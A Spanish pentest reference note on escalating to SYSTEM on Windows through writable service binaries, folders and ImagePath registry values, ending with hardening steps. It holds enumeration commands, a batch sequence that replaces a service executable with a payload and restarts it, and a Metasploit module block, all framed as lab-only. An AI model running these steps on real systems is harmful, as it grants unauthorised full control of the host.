---
tags: [pentest, privesc, windows, servicios, permissions]
---

# Service Misconfigurations

Los servicios Windows casi siempre corren como **`LocalSystem` (SYSTEM)**. Si puedes modificar su binario, su carpeta o su configuración → **SYSTEM**. Solo en lab/scope autorizado.

## 1. Enumerar servicios y su dueño

| Comando | Para qué sirve |
|---|---|
| `sc query state= all` | Lista todos los servicios (nombre, estado) |
| `sc qc SERVICIO` | Muestra `BINARY_PATH_NAME` (ruta + args), `START_TYPE` y `SERVICE_START_NAME` (cuenta) |
| `wmic service get name,pathname,startmode,startname` | Tabla completa de ruta, arranque y cuenta de todos los servicios |
| `Get-CimInstance Win32_Service \| Select Name,PathName,StartMode,StartName` | Versión PowerShell/CIM |
| `icacls "C:\ruta\al\servicio.exe"` | Muestra si tu usuario tiene `M` (Modify) o `F` (Full control) sobre el binario |
| `icacls "C:\Program Files\MiApp"` | Muestra si puedes escribir en la carpeta (crear/reemplazar el EXE o una DLL) |

Interpretación de `icacls`:
- `(M)` = Modify → puedes sobrescribir el archivo.
- `(F)` = Full control → puedes borrar y recrear.
- `(RX)` = Read & Execute → **no** puedes modificar.
- `Everyone:(M)` o `BUILTIN\Users:(M)` → vulnerable.

## 2. Binario o carpeta escribible

```bat
:: 1) Comprobar permisos
icacls "C:\Program Files\VulnSvc\service.exe"
:: 2) En lab: generar un exe de prueba (msfvenom) y sustituir el binario
copy /Y "C:\Windows\System32\cmd.exe" "C:\Program Files\VulnSvc\service.exe.bak"
copy /Y C:\Windows\Temp\payload.exe "C:\Program Files\VulnSvc\service.exe"
:: 3) Reiniciar el servicio para ejecutar el nuevo binario como SYSTEM
sc stop VulnSvc
sc start VulnSvc
:: 4) Restaurar el original tras la prueba
copy /Y "C:\Program Files\VulnSvc\service.exe.bak" "C:\Program Files\VulnSvc\service.exe"
```

Si no puedes parar el servicio pero sí escribir en la carpeta: **DLL Hijacking** (ver [[DLL Hijacking]]) o eliminar/mover el EXE y recrearlo.

## 3. `SERVICE_START_NAME` con cuenta privilegiada + contraseña recuperable

Si el servicio corre como un usuario de dominio y puedes leer su contraseña en el registro (`HKLM\SYSTEM\CurrentControlSet\Services\...\ObjectName` / `sc qc` / `Get-Service`), considera también `SeImpersonatePrivilege`.

## 4. `ImagePath` con comandos arbitrarios

`HKLM\SYSTEM\CurrentControlSet\Services\<nombre>\ImagePath` puede apuntar a `cmd.exe /c ...` o a un script:

```powershell
# Para qué sirve: leer el valor exacto de ImagePath
Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Services\VulnSvc' -Name ImagePath
```

Si `ImagePath` es editable → sustituye el comando y reinicia.

## 5. Metasploit automatizado (lab)

```msf
use exploit/windows/local/service_permissions
set SESSION <id>
set AGGRESSIVE true      # prueba crear/sobrescribir servicios
run
```
> `AGGRESSIVE` es ruidoso: puede crear nuevos servicios. Usar solo en lab aislado.

## Defensa

```powershell
# Permisos estrictos en binarios y carpetas de servicios
icacls "C:\Program Files\MiApp" /inheritance:r /grant:r "SYSTEM:(OI)(CI)F" "Administrators:(OI)(CI)F"
# Servicio con menor privilegio: cuenta virtual o gMSA en vez de LocalSystem
sc config VulnSvc obj= "NT SERVICE\VulnSvc"
# Habilitar SMB signing /WDAC / AppLocker para impedir ejecución de binarios no firmados
```

Ver [[08-PRIVESC-WINDOWS/Unquoted Service Paths|Unquoted Service Paths]] y [[08-PRIVESC-WINDOWS/Windows Privilege Escalation Checklist|Checklist]].
